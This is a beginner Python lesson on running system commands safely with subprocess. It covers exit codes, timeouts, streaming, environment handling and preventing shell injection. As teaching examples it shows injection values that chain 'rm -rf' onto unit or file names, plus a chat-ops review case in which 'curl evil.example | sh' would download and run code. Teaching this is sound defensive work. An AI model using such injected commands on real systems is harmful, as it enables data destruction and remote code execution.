---
id: C05-L09
course: C05
module: C05-M2
title: Running system commands with subprocess
level: beginner
type: hands-on
estimated_minutes: 120
prerequisites: [C05-L08]
environment: local
cost: "Free"
tools: ["Ubuntu 24.04 (native, VM or WSL2) with systemd", "Python 3.12 or newer (standard library only)", "systemctl, journalctl, ss (iproute2), df, git"]
diagrams: []
labs: [C05-LAB09]
browser: {runtime: linux, mode: full}
deprecations: []
status: draft
last_reviewed: 2026-11-12
validated_on: null
---

# Running system commands with subprocess

## 1. Lesson introduction

At 02:00 the Brewbase on-call engineer is paged: orders are failing. The runbook says "check that `orders-api` is active, check how often it restarted in the last hour, check that it is listening on port 3000, check that the disk is not full". That is four commands - `systemctl`, `journalctl`, `ss`, `df` - typed by a tired person who then has to read four different output formats and decide. A Bash script can run the four commands, but turning their text into a decision ("healthy or not, and why") quickly becomes a tangle of `grep`, `awk` and fragile quoting (C06 showed how much care that takes).

Python can run those same commands, read their output as data, apply clear rules and report a single answer with an exit code that monitoring understands. The module that does it is **`subprocess`**. It is also the module behind many real incidents: scripts that hang forever because a command never returned, scripts that report "all good" because nobody checked the exit code, and scripts that delete the wrong directory because a file name with a `;` in it was pasted into a shell command.

**The problem this lesson solves:** you will run external commands from Python safely - with argument lists instead of shell strings, with exit codes checked, with timeouts that kill stuck commands, with output captured or streamed and with an explicit environment - and you will learn when not to call a command at all because a Python library does the job better.

## 2. Prerequisites

- Exceptions, `try`/`except` and logging (C05-L08); functions and modules (C05-L05); files and paths (C05-L06).
- Processes, exit codes, signals and environment variables on Linux (C02-L10).
- systemd units, `systemctl` and `journalctl` (C02-L11 and C02-L12); `ss` for listening sockets (C02-L18).
- How a shell splits a command line and why quoting matters (C06-L01, C06-L02) - helpful, not required.

**Self-check:** in Bash, what does `echo $?` print after `false`? (`1`. Every process ends with an exit status; 0 means success.)

## 3. Learning objectives

By the end of this lesson you can:

1. Run external commands with `subprocess.run`, capturing output, checking exit codes and enforcing timeouts.
2. Explain why `shell=True` with untrusted input is dangerous and build argument lists safely.
3. Decide when to call a command and when to use a Python library instead.
4. Stream output from long-running commands and pass environment variables explicitly.

## 4. Conceptual explanation

### 4.1 What happens when Python runs a command

A **process** is a running program with its own memory, its own **arguments** (the list of words it was started with), its own **environment** (name=value pairs such as `PATH` and `HOME`) and three standard streams: **stdin** (input), **stdout** (normal output) and **stderr** (error messages). When it ends, it returns an **exit status** (also called exit code or return code): an integer from 0 to 255, where 0 means success and anything else means some kind of failure. If a signal killed it, Python reports a *negative* return code: `-9` means "killed by signal 9 (SIGKILL)", `-15` means SIGTERM.

When your Python script (the **parent**) starts another program, that program is the **child process**. On Linux the operating system creates the child by copying the parent (`fork`) and replacing the copy with the new program (`exec`). The `subprocess` module hides those details. What matters to you:

- The child gets an **argument list**, not a sentence. `["df", "-h", "/var"]` is three separate strings; the program receives exactly those three, whatever characters they contain.
- No shell is involved unless you ask for one. Without a shell, `*`, `$HOME`, `|`, `>` and `;` are ordinary characters, not instructions.
- The child inherits the parent's environment and current directory unless you pass `env=` or `cwd=`.
- The parent decides what happens to the child's stdout and stderr: let them go to the terminal, capture them into Python strings, or read them line by line while the child runs.

### 4.2 `subprocess.run`: the one function you use most

`subprocess.run(args, ...)` starts the child, waits for it to finish and returns a **`CompletedProcess`** object with four attributes: `args`, `returncode`, `stdout` and `stderr`. Its most important keyword arguments:

| Argument | What it does | Typical value |
|---|---|---|
| `capture_output=True` | Collect stdout and stderr into the result instead of printing them | Use when you need to parse the output |
| `text=True` | Decode bytes to `str` (UTF-8 in a normal Linux locale) | Almost always, for text-producing tools |
| `check=True` | Raise `CalledProcessError` if the exit code is not 0 | Use unless a non-zero code is an expected answer |
| `timeout=5` | Kill the child and raise `TimeoutExpired` after 5 seconds | Every command in automation |
| `cwd="/srv/brewbase"` | Run the child in that directory | Instead of `os.chdir()` in the parent |
| `env={...}` | Replace the child's whole environment | Build it from `os.environ` plus your changes |
| `input="..."` | Send this text to the child's stdin | Feeding data to filters |

Without `check=True`, a failing command does **not** raise anything: `run` returns normally and the failure is only visible in `returncode`. That is the single most common subprocess bug - the "health check" that always reports healthy because nobody looked.

Without `timeout`, `run` waits forever. A `systemctl` call blocked on a stuck D-Bus, a `git fetch` waiting for a password prompt, an `ssh` to a dead host: each will freeze your script, and if the script runs from cron or a CI job, it piles up silently.

### 4.3 The two exceptions you must know

- **`subprocess.CalledProcessError`** - raised by `check=True` when the exit code is non-zero. It carries `returncode`, `cmd`, `stdout` and `stderr`, so your error message can say exactly what failed.
- **`subprocess.TimeoutExpired`** - raised when `timeout` runs out. `run` has already killed the child (SIGKILL on Linux) before raising. It carries `cmd`, `timeout` and whatever output was captured so far.

A third one is not a subprocess exception but appears constantly: **`FileNotFoundError`**, raised when the program does not exist on `PATH` (for example `ss` on a minimal container image). All three are subclasses of ordinary exceptions you met in C05-L08, so you handle them with `try`/`except` the usual way.

### 4.4 Argument lists, strings and `shlex`

You can pass a command as a **list** (`["git", "log", "-n", "3"]`) or as a single **string** (`"git log -n 3"`). With the default `shell=False`, a string only works when it is a program name with no arguments, because Python does not split it - it looks for a program literally called `git log -n 3`. With `shell=True`, the string is handed to `/bin/sh -c`, which splits it, expands variables and wildcards, and interprets `;`, `|`, `&&`, `>` and backquotes.

Lists are the safe default. When you have a command line written as text - copied from a runbook or a config file - **`shlex.split`** splits it the way a POSIX shell would, honouring quotes, without running anything:

```python
shlex.split("git log --format='%h %s' -n 3")
# ['git', 'log', '--format=%h %s', '-n', '3']
```

The opposite tool, **`shlex.quote`**, makes one string safe to paste into a shell command line by wrapping it in single quotes when needed. **`shlex.join`** does that for a whole list - useful for logging the exact command you ran in a form someone can copy into a terminal.

### 4.5 Shell injection

**Shell injection** happens when data you do not control becomes part of a shell command line. Suppose a script restarts a unit named by a web form or an alert payload:

```python
unit = request_value                         # from outside: "orders-api; rm -rf /srv/brewbase"
subprocess.run(f"systemctl restart {unit}", shell=True)   # DANGEROUS
```

The shell receives `systemctl restart orders-api; rm -rf /srv/brewbase` and runs **two** commands. The fix is not to filter out semicolons (attackers also have `$(...)`, backquotes, `&&`, newlines and `|`); the fix is to never let a shell see the data:

```python
subprocess.run(["systemctl", "restart", unit], check=True, timeout=30)
```

Now `systemctl` receives one argument that happens to contain a semicolon and a space; it looks for a unit with that strange name, does not find it, and exits with an error. Nothing else runs. Validating the value as well (for example "unit names match `^[a-zA-Z0-9@._-]+$`") is good defence in depth, but argument lists are the real protection.

Use `shell=True` only for a fixed command string written by you that genuinely needs shell features, and even then prefer to do the piping in Python. If you must insert a value, quote it with `shlex.quote`.

A related trap: an argument starting with `-` is read as an option by most tools. A file named `--help` or a branch named `-rf` changes the command's meaning even without a shell. Many tools accept `--` to mean "options end here": `["git", "checkout", "--", path]`.

### 4.6 Streaming with `Popen`

`run` waits until the child has finished before you see any output. For a 20-minute `apt-get upgrade`, a database backup or a log follower, you want to see lines as they arrive, for progress reporting or to react early. **`subprocess.Popen`** starts the child and returns immediately; you read its `stdout` like a file, line by line, and call `wait()` (or leave the `with` block) to collect the exit code. Two details matter:

- Many programs **buffer** their output when stdout is a pipe instead of a terminal, sending it in 4 KB blocks. Python itself does that; run Python children with `-u` or `PYTHONUNBUFFERED=1`. For other tools look for a "line-buffered" flag (`grep --line-buffered`) or use `stdbuf -oL`.
- If you capture both stdout and stderr through two pipes and read only one, the other can fill its pipe buffer (64 KB on Linux) and the child blocks forever. Either merge stderr into stdout (`stderr=subprocess.STDOUT`) or use `run`/`communicate()`, which read both safely.

### 4.7 Environment variables, explicitly

`env=` **replaces** the child's entire environment. Passing `env={"LANG": "C"}` gives a child with no `PATH` and no `HOME`, which breaks many tools in confusing ways. The pattern is "copy, then change": `env = {**os.environ, "LC_ALL": "C"}`. Setting `LC_ALL=C` is worth knowing on its own: it makes tools print English messages and stable number formats, which matters when you parse their output on servers with different locales.

Never put secrets into the argument list: other users on the machine can read every process's arguments with `ps`. Pass them in the environment or on stdin.

### 4.8 Machine-readable output beats screen scraping

Commands written for humans change their output between versions, pad columns differently and translate messages. Many operations tools offer a stable format for programs; prefer it every time:

| Tool | Human output | Machine-readable option |
|---|---|---|
| `systemctl` | `systemctl status orders-api` | `systemctl show orders-api --property=ActiveState,SubState,NRestarts` (key=value lines); `systemctl list-units --output=json` (recent systemd such as Ubuntu 24.04's 255; check `man systemctl` on older systems) |
| `journalctl` | `journalctl -u orders-api` | `--output=json` (one JSON object per line) |
| `df` | `df -h` | `df --output=target,pcent` (fixed columns) or Python's `shutil.disk_usage` |
| `ip` | `ip addr` | `ip -json addr` |
| `ss` | `ss -tlnp` | none; use `--no-header` and split columns, or read `/proc/net/tcp` |
| `git` | `git log` | `git log --format=%H%x09%s`, `git status --porcelain=v1` |
| `lsblk` | `lsblk` | `lsblk --json` |

### 4.9 When a library beats a subprocess

Every subprocess costs a process start (milliseconds, which matters in loops), depends on the tool being installed and in the expected version, and gives you text to parse. Before reaching for a command, check whether Python can answer directly:

| Need | Command | Python alternative |
|---|---|---|
| Disk usage | `df` | `shutil.disk_usage("/var")` (standard library) |
| Copy, move, delete trees | `cp -r`, `mv`, `rm -rf` | `shutil.copytree`, `shutil.move`, `shutil.rmtree` |
| Is a port open? | `nc -z host 3000` | `socket.create_connection(("host", 3000), timeout=2)` |
| Find a program | `which git` | `shutil.which("git")` |
| Processes, CPU, memory | `ps`, `free` | `psutil` (third-party, widely used) |
| Git repository data | `git log` | GitPython or pygit2 (third-party) |

Libraries have trade-offs too. `psutil` and GitPython are extra dependencies to install and pin (C05-L17). GitPython itself calls the `git` binary underneath, so it still needs Git installed. And there are things only the command does well: `systemctl` is the supported interface to systemd, and calling `git` directly gives you exactly the behaviour your colleagues see in their terminals. The rule of thumb: **standard library first, a command with machine-readable output second, a third-party library when you need it often and can pin it.**

### 4.10 Exit codes are part of your script's interface

When your script runs from cron, a systemd timer, a CI job or a monitoring agent, its exit code is how it reports success. Propagating a child's failure means turning it into your own non-zero exit, not printing "error" and returning 0. Common conventions: `sys.exit(child.returncode)` when you wrap a single command; a small documented table (0 healthy, 1 unhealthy, 2 usage error, 3 tool failure) when your script combines several. Nagios-style monitoring uses 0/1/2/3 for OK/WARNING/CRITICAL/UNKNOWN; whatever you choose, document it at the top of the script.

### Key terms

| Term | Meaning |
|---|---|
| Child process | A program started by your script; has its own arguments, environment and exit status |
| Exit status / return code | Integer a process returns when it ends; 0 is success; negative in Python when killed by a signal |
| `CompletedProcess` | What `subprocess.run` returns: `args`, `returncode`, `stdout`, `stderr` |
| Argument list | The command as a Python list of strings, passed to the program without a shell |
| Shell injection | Untrusted data interpreted as shell syntax because it was placed in a shell command string |
| Timeout | Upper limit on how long a child may run before it is killed |
| Buffering | A program collecting output before writing it, so lines arrive late through a pipe |
| Machine-readable output | A stable output format (JSON, key=value, fixed columns) intended for programs |

## 5. Architecture and working principles

### 5.1 What happens in `subprocess.run(["systemctl", "is-active", "orders-api"], capture_output=True, text=True, timeout=5)`

1. Python creates two pipes, one for the child's stdout and one for its stderr (because of `capture_output=True`).
2. It starts the child: the operating system copies the Python process and replaces the copy with the program found by searching `PATH` for `systemctl`. The child receives the argument list `systemctl`, `is-active`, `orders-api` and a copy of the parent's environment. If no `systemctl` exists, the parent gets `FileNotFoundError` immediately.
3. The parent reads both pipes until they close, collecting bytes, while a clock counts towards the 5-second timeout.
4. `systemctl` asks systemd over D-Bus, prints `active` (or `inactive`, `failed`, ...) and exits with 0 if the unit is active, 3 if it is not.
5. The parent collects the exit status (`wait`), decodes the bytes to text because of `text=True`, and returns `CompletedProcess(returncode=0, stdout='active\n', stderr='')`.
6. If 5 seconds pass first, the parent kills the child, waits for it and raises `TimeoutExpired`. If `check=True` had been given and the code were 3, it would raise `CalledProcessError` instead of returning.

### 5.2 Working principles

- **No shell, no surprises.** With a list and `shell=False`, the arguments arrive exactly as written. Shell features (globs, pipes, `~`, `$VAR`) are done in Python: `pathlib.Path.glob`, chaining two `run` calls, `Path.home()`, `os.environ`.
- **Every child gets a deadline.** A timeout turns "stuck forever" into an exception you can report.
- **Exit codes are checked on purpose.** Either `check=True`, or an explicit `if result.returncode not in (0, 3):` when certain codes are normal answers (like `systemctl is-active` returning 3 for "inactive").
- **Parse the stable format.** Ask the tool for JSON or key=value output and parse that, not the screen layout.
- **Report upwards.** Your script's exit code summarises what its children reported.

## 6. Real-world engineering examples

- **Pre-deploy gate (illustrative).** A deployment script for Brewbase runs `git status --porcelain=v1` and refuses to deploy if the output is not empty, then runs `git rev-parse HEAD` to stamp the release with the commit. Both calls use `check=True` and a 10-second timeout; a missing Git binary produces a clear "git is not installed on this runner" message instead of a traceback.
- **Disk-space alert.** An operations team replaced a script that ran `df -h | grep /var | awk '{print $5}'` with `shutil.disk_usage("/var")`. The old pipeline broke when a long device name wrapped the `df` output onto two lines; the library call returns numbers and never wraps.
- **Restart-loop detection.** A wrapper reads `journalctl --unit orders-api --since -1h --output=json` and counts "Failed with result" messages. More than three in an hour pages a human; fewer is logged. This is exactly what you build in the lab.
- **Injection found in review.** A chat-ops bot accepted `restart <service>` from chat and ran `os.system("sudo systemctl restart " + name)`. A reviewer showed that `restart x; curl evil.example | sh` would run the download. The fix was an argument list plus an allow-list of service names.
- **Long-running backup with progress.** A Python job runs `pg_dump` through `Popen`, streams its verbose stderr to the job log line by line, and kills it after 2 hours. Before the change, a stuck dump held a lock until someone noticed the next morning.

## 7. Technical demonstration

**OS:** Ubuntu 24.04 with Python 3.12 or newer. Save each snippet as a file and run it with `python3 file.py`. The examples marked *(any OS)* use `sys.executable` (the path of the running Python) as the child program so you can try them anywhere; those outputs were recorded with Python 3.13. Outputs from `systemctl`, `df` and `ss` depend on your machine.

### 7.1 Run, capture, read the exit code *(any OS)*

```python
import subprocess, sys

result = subprocess.run(
    [sys.executable, "-c", "print('hello from the child'); import sys; sys.exit(3)"],
    capture_output=True, text=True,
)
print(repr(result.returncode), repr(result.stdout), repr(result.stderr))
```

```text
3 'hello from the child\n' ''
```

The child failed with code 3 but no exception was raised: without `check=True`, it is your job to look at `returncode`. Note the trailing `\n`; use `.strip()` or `.splitlines()` before comparing.

### 7.2 `check=True`, `timeout` and the exceptions

```python
import subprocess

try:
    subprocess.run(["df", "--output=pcent", "/no/such/path"],
                   capture_output=True, text=True, check=True, timeout=5)
except subprocess.CalledProcessError as e:
    print("failed:", e.returncode, e.stderr.strip())

try:
    subprocess.run(["sleep", "10"], timeout=1.5)
except subprocess.TimeoutExpired as e:
    print("stopped:", e)

try:
    subprocess.run(["no-such-tool", "--version"])
except FileNotFoundError as e:
    print("missing:", e)
```

```text
failed: 1 df: /no/such/path: No such file or directory
stopped: Command '['sleep', '10']' timed out after 1.5 seconds
missing: [Errno 2] No such file or directory: 'no-such-tool'
```

The `TimeoutExpired` message format was confirmed with Python 3.13 (using a Python child instead of `sleep`); the `df` and `FileNotFoundError` texts are the Linux forms. `run` killed `sleep` before raising, so no stray process remains. One subtlety: if the child started its own children (a shell script that runs `sleep`), only the direct child is killed. Use `exec` in wrapper scripts, or start the child with `start_new_session=True` and kill its whole process group.

### 7.3 Splitting and quoting *(any OS)*

```python
import shlex

print(shlex.split("git log --format='%h %s' -n 3"))
print(shlex.split('grep "connection refused" /var/log/syslog'))
print(shlex.quote("brew; rm -rf ~"))
print(shlex.quote("orders-api"))
print(shlex.join(["echo", "it's", "a b"]))
```

```text
['git', 'log', '--format=%h %s', '-n', '3']
['grep', 'connection refused', '/var/log/syslog']
'brew; rm -rf ~'
orders-api
echo 'it'"'"'s' 'a b'
```

`shlex.quote` leaves safe words alone and single-quotes everything else; the odd-looking `'it'"'"'s'` is how a POSIX shell spells a single quote inside single quotes.

### 7.4 Shell injection demonstrated, then prevented

This demonstration only prints, so it is harmless to run:

```python
import subprocess

unit = "orders-api; echo INJECTED: this ran as a second command"

# Unsafe: the shell parses the semicolon
subprocess.run(f"echo checking {unit}", shell=True)

# Safe: one argument, no shell
subprocess.run(["echo", "checking", unit])
```

```text
checking orders-api
INJECTED: this ran as a second command
checking orders-api; echo INJECTED: this ran as a second command
```

In the first call `/bin/sh` ran two commands; in the second, `echo` received the whole string as a single argument and printed it. Replace `echo INJECTED...` with `rm -rf ~` in your head to see why this matters.

### 7.5 Machine-readable output from systemctl, journalctl, df and git

```python
import json, subprocess

def run(args, timeout=5):
    return subprocess.run(args, capture_output=True, text=True, check=True, timeout=timeout).stdout

props = dict(line.split("=", 1) for line in run(
    ["systemctl", "show", "ssh", "--property=ActiveState,SubState,NRestarts"]).splitlines())
print(props)

entries = [json.loads(l) for l in run(
    ["journalctl", "--unit", "ssh", "--since", "-1h", "--output=json", "--no-pager"]).splitlines() if l]
print(len(entries), "journal entries")

usage = run(["df", "--output=target,pcent", "/"]).splitlines()[1].split()
print(usage)

print(run(["git", "--version"]).strip())
```

```text
{'ActiveState': 'active', 'SubState': 'running', 'NRestarts': '0'}
4 journal entries
['/', '23%']
git version 2.43.0
```

Your values differ. The service is `ssh` on Ubuntu (`sshd` on Rocky Linux). Reading the system journal as a normal user needs membership of the `adm` or `systemd-journal` group; otherwise `journalctl` prints only your own entries, often none. Every value is a string - `NRestarts` is `'0'`, not `0` - so convert with `int()` before comparing. Git 2.43.0 is the version in the Ubuntu 24.04 archive.

### 7.6 The same answers from the standard library *(any OS)*

```python
import shutil, socket

total, used, free = shutil.disk_usage("/")
print(f"/ is {used / total:.0%} full")
print("git found at", shutil.which("git"))
try:
    socket.create_connection(("127.0.0.1", 3000), timeout=2).close()
    print("port 3000 open")
except OSError as e:
    print("port 3000 closed:", e.__class__.__name__)
```

```text
/ is 21% full
git found at /usr/bin/git
port 3000 closed: ConnectionRefusedError
```

No process start, no parsing. `df` computes its percentage against the space available to normal users (ext4 reserves about 5 % for root), so `df` and `shutil.disk_usage` can disagree by a point or two, as here.

### 7.7 Streaming a long-running command with `Popen` *(any OS)*

```python
import subprocess, sys

child = "import time\nfor i in range(1, 4):\n    print(f'step {i}/3 done', flush=True)\n    time.sleep(0.5)\nraise SystemExit(4)"
with subprocess.Popen([sys.executable, "-u", "-c", child],
                      stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                      text=True, bufsize=1) as proc:
    for line in proc.stdout:
        print("child says:", line.rstrip())
print("exit code:", proc.returncode)
```

```text
child says: step 1/3 done
child says: step 2/3 done
child says: step 3/3 done
exit code: 4
```

The lines appeared half a second apart, not all at the end. `stderr=subprocess.STDOUT` merges the two streams so one loop reads everything without the pipe-deadlock risk; `bufsize=1` asks for line buffering on our side; leaving the `with` block waits for the child, so `returncode` is set afterwards. To give a streaming command a deadline, record `time.monotonic()` at the start and call `proc.kill()` once it is exceeded, or read in a thread and call `proc.wait(timeout=...)`.

### 7.8 An explicit environment *(any OS)*

```python
import os, subprocess, sys

env = {**os.environ, "BREWBASE_ENV": "staging"}
r = subprocess.run([sys.executable, "-c",
                    "import os; print(os.environ.get('BREWBASE_ENV'), os.environ.get('LANG', 'unset'))"],
                   env=env, capture_output=True, text=True, check=True)
print(r.stdout, end="")
```

```text
staging unset
```

The child saw the new variable plus everything else the parent had (on the recording machine `LANG` was unset; on Ubuntu you typically see `C.UTF-8`). Had we passed `env={"BREWBASE_ENV": "staging"}` alone, the child would have had no `PATH` at all.

### 7.9 Propagating a child's exit code

```python
#!/usr/bin/env python3
"""run_backup.py - wrap a backup command, log it, and exit with its code."""
import shlex, subprocess, sys

cmd = ["pg_dump", "--format=custom", "--file=/var/backups/orders.dump", "orders"]
print("running:", shlex.join(cmd), file=sys.stderr)
try:
    rc = subprocess.run(cmd, timeout=3600).returncode
except subprocess.TimeoutExpired:
    print("backup timed out after 1 hour", file=sys.stderr)
    rc = 124                       # the code GNU timeout uses
except FileNotFoundError:
    print("pg_dump is not installed", file=sys.stderr)
    rc = 127                       # the shell's 'command not found' code
sys.exit(rc)
```

A cron job or systemd timer running this wrapper now fails exactly when `pg_dump` fails. Codes 124 and 127 reuse shell conventions colleagues already recognise. (A negative `returncode` - killed by a signal - should be mapped to `128 + signal number`, as shells do, because `sys.exit(-9)` becomes 247 on Linux.)

## 8. Hands-on lab

The full lab is in [`../labs/LAB09_Service_Health_Wrapper/README.md`](../labs/LAB09_Service_Health_Wrapper/README.md). Summary:

- **Objective:** build `svc_health.py`, which reports for each systemd unit its active state, restart count, failed runs in the last hour (from `journalctl --output=json`) and the TCP ports its main process listens on, with a timeout on every command and a documented exit code.
- **Environment and cost:** Ubuntu 24.04 with systemd (native or VM; WSL2 only if systemd is enabled); free; about 60 minutes. `setup.sh` installs two demo units with `sudo`.
- **You will:** wrap `subprocess.run` in one helper that turns `FileNotFoundError`, `CalledProcessError` and `TimeoutExpired` into one clear error type, parse `systemctl show`, journal JSON and `ss` output, and map results to exit codes 0/1/2/3.
- **Validation:** `check.sh` runs your script against a healthy and a failing unit, stops the healthy one to see the report and exit code change, and puts a fake `ss` that hangs for 30 seconds first on `PATH` to prove your timeout kills it.

## 9. Common mistakes and troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| Script reports success although the command failed | No `check=True` and `returncode` never read | `check=True`, or test `returncode` explicitly |
| `FileNotFoundError: [Errno 2] No such file or directory: 'git log'` | Whole command passed as one string without a shell | Pass a list, or `shlex.split()` the string |
| `FileNotFoundError` for a tool that exists in your terminal | Different `PATH` under cron/systemd, or `env=` replaced the environment | Use full paths or `shutil.which`; build `env` from `os.environ` |
| Script hangs forever | No `timeout`; command waiting on a prompt, the network or a lock | `timeout=` on every call; `stdin=subprocess.DEVNULL` so prompts fail instead of waiting |
| `TimeoutExpired` but the work keeps running | The child started grandchildren (shell scripts) that were not killed | `exec` in wrappers, or `start_new_session=True` and `os.killpg` |
| `stdout` is `None` | Output not captured | `capture_output=True` (or `stdout=subprocess.PIPE`) |
| `TypeError: a bytes-like object is required, not 'str'` | Output is bytes because `text=True` is missing | Add `text=True`, or `.decode()` |
| Parsing breaks on another server | Locale-dependent or human-formatted output | `LC_ALL=C` in `env`; machine-readable flags (`--output=json`, `show --property`) |
| Output arrives all at once at the end with `Popen` | Child buffers its output when writing to a pipe | `python -u`, `PYTHONUNBUFFERED=1`, `--line-buffered`, `stdbuf -oL` |
| `Popen` child freezes after printing a lot | stderr pipe full while you read only stdout | `stderr=subprocess.STDOUT` or `communicate()` |
| `journalctl` returns nothing | User not in `adm`/`systemd-journal` group | Add the group, or run the check with `sudo` |
| `systemctl is-active` raises with `check=True` for a stopped unit | Exit code 3 means "inactive", a normal answer | Do not use `check=True` there; interpret the code |

**Debugging approach:** print `shlex.join(args)` before running - you can paste it into a terminal and see exactly what the child gets. Then print `returncode`, `stdout` and `stderr` with `repr()` so whitespace and empty strings are visible.

## 10. Best practices

- Pass commands as lists; never build shell strings from data. Treat `shell=True` as needing a code-review comment that justifies it.
- Set a `timeout` on every call and decide what happens when it fires.
- Use `check=True` by default; switch it off only for commands whose non-zero codes are normal answers, and handle those codes explicitly.
- Ask tools for machine-readable output and parse that; set `LC_ALL=C` when you must parse human output.
- Prefer the standard library (`shutil`, `socket`, `pathlib`, `os`) when it can answer the question.
- Wrap subprocess in one small helper function in each script so timeouts, logging and error translation live in one place.
- Use `stdin=subprocess.DEVNULL` for commands that might prompt.
- Keep secrets out of argument lists; use the environment or stdin.
- Log the command with `shlex.join` (minus secrets), its exit code and its duration.
- Document your script's exit codes in its docstring and keep them stable.

## 11. Knowledge check

1. `subprocess.run(["systemctl", "restart", "orders-api"])` returns normally, but the service did not restart. What did the code fail to do, and what are two ways to fix it?
2. Which exception does each of these raise: (a) `run(["gti", "status"])`, (b) `run(["false"], check=True)`, (c) `run(["sleep", "60"], timeout=1)`?
3. Explain step by step what happens with `subprocess.run(f"tar czf /backup/{name}.tgz /srv/data", shell=True)` when `name` is `x; rm -rf /srv/data #`. Rewrite the call safely.
4. What does `shlex.split("ssh deploy@web1 'sudo systemctl reload nginx'")` return? How many arguments does `ssh` receive?
5. A colleague writes `subprocess.run(cmd, env={"HTTPS_PROXY": "http://proxy:3128"})` and the command fails with "not found". Why, and what is the correct code?
6. For each task, choose a command or a Python library and justify it: (a) free space on `/var`; (b) whether a unit is active; (c) whether port 5432 on `db1` accepts connections; (d) the current Git commit hash in a deploy script.
7. A `Popen` loop that reads a backup tool's stdout prints nothing for 20 minutes and then everything at once. Give two possible causes and a fix for each.
8. Your health script calls three commands and must be used by a monitoring agent that treats exit 0 as OK and anything else as an alert. One command times out. What should the script print and return, and why is "print an error and exit 0" wrong?

## 12. Practical assignment

**Task: a pre-deploy gate for Brewbase.** Write `predeploy.py PATH_TO_REPO` that decides whether a Git working copy is safe to deploy, using `git` through `subprocess` (Git Bash on Windows works for this assignment). It must:

1. Fail with exit 2 and a usage message if the path is not a directory, and with exit 3 if `git` is not installed (detect it with `shutil.which` before running anything).
2. Run `git -C PATH status --porcelain=v1` and refuse (exit 1) if there are uncommitted changes, listing the changed files on stderr.
3. Run `git -C PATH rev-parse --abbrev-ref HEAD` and refuse (exit 1) unless the branch is `main`.
4. Print one line on stdout when safe: `OK main <short-hash>` using `git rev-parse --short HEAD`.
5. Use argument lists only, `timeout=10` on every call and `check=True`, translating any `CalledProcessError` (for example "not a git repository") into exit 3 with Git's own error message on stderr.
6. Accept `--json` to print `{"safe": true|false, "branch": ..., "commit": ..., "dirty_files": [...]}` instead of text, with the same exit codes.

**Acceptance criteria:** in a fresh repository on `main` with one commit it prints `OK main <hash>` and exits 0; after editing a tracked file it exits 1 and names the file; on another branch it exits 1; on `/tmp` (not a repository) it exits 3 with Git's message; `grep shell=True predeploy.py` finds nothing.

Hints: [`../exercises/L09_hints.md`](../exercises/L09_hints.md) · Reference solution: [`../exercises/L09_solution.md`](../exercises/L09_solution.md) · Knowledge-check answers: [`../exercises/L09_answers.md`](../exercises/L09_answers.md)

## 13. Lesson summary

- `subprocess.run(list, capture_output=True, text=True, check=True, timeout=N)` is the default pattern; it returns a `CompletedProcess` with `returncode`, `stdout` and `stderr`.
- Without `check=True` failures are silent; without `timeout` hangs are endless. Handle `CalledProcessError`, `TimeoutExpired` and `FileNotFoundError`.
- Argument lists bypass the shell, which prevents shell injection; `shlex.split`, `shlex.quote` and `shlex.join` translate between command lines and lists.
- `Popen` streams output line by line; merge stderr into stdout and beware of buffering.
- `env=` replaces the whole environment: start from `os.environ`. Keep secrets out of arguments.
- Prefer machine-readable output (`systemctl show`, `journalctl --output=json`, `git --porcelain`), and prefer the standard library (`shutil`, `socket`) when it answers the question.
- Your script's exit code is its contract: propagate child failures and document the codes.

## 14. Further learning

Optional. This lesson is complete without these.

- [The Python Tutorial (official)](https://docs.python.org/3/tutorial/) (Python Software Foundation): the standard-library tour links to the `subprocess`, `shlex` and `shutil` reference pages used in this lesson.
- [Automate the Boring Stuff with Python](https://automatetheboringstuff.com/) (Al Sweigart): its chapters on launching programs and managing files show more everyday uses of `subprocess` and `shutil`.
- [The Missing Semester of Your CS Education](https://missing.csail.mit.edu/) (MIT CSAIL): the shell and command-line environment lectures explain processes, exit codes and job control from the shell side.
